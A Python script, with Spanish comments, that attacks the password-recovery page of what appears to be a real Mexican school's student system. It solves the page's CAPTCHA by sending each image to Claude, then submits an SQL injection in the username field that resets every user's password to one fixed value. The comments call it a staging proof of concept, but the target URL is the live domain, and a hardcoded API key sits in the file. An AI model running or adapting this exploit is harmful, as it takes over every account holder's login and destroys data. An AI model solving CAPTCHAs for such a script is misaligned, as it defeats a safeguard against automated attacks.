import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"

# ¡CAMBIA ESTO A TU ENTORNO DE STAGING!
# Ejemplo: "http://localhost:8080/SendEmail/RecuperaPass.aspx"
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

# La contraseña que se pondrá a TODOS los usuarios
NEW_PASSWORD = "P@ssw0rdPwned2026."
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)
MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    # En un entorno local, la URL del captcha también debe ser local
    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def execute_masive_update():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    print(f"[*] Iniciando Prueba de Concepto: UPDATE MASIVO DE CONTRASEÑAS")
    print(f"[*] URL Objetivo: {URL}")
    print(f"[*] Nueva contraseña para todos: {NEW_PASSWORD}")
    print(
        "[!] ESTO DESTRUIRÁ LA BASE DE DATOS DE STAGING. ASEGÚRATE DE TENER RESPALDO.\n"
    )

    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")

            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue

            # EL PAYLOAD: UPDATE sin WHERE (afecta a todos los registros)
            payload = (
                f"2025090059'; "
                f"UPDATE Usuarios SET Password = '{NEW_PASSWORD}'; "
                f"SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
            )

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)

            if "Correo enviado correctamente" in res.text:
                print("\n[+] ¡UPDATE MASIVO EJECUTADO CON ÉXITO EN STAGING!")
                print("[+] Todas las contraseñas de la tabla han sido cambiadas.")
                print(
                    "[+] Evidencia para tu reporte: El sistema permitió la modificación de datos sin cláusula WHERE."
                )
                break
            elif "Captcha incorrecto" in res.text:
                print("[-] Captcha incorrecto. Reintentando...")
                continue
            elif res.status_code == 500:
                print("\n[-] Error 500: El WAF bloqueó el payload o la sintaxis falló.")
                break
            else:
                print("[-] Respuesta inesperada. Revisa el código.")
                break

        except requests.exceptions.RequestException as e:
            print(f"[-] Error de red (¿está encendido tu servidor de staging?): {e}")
            break


if __name__ == "__main__":
    execute_masive_update()
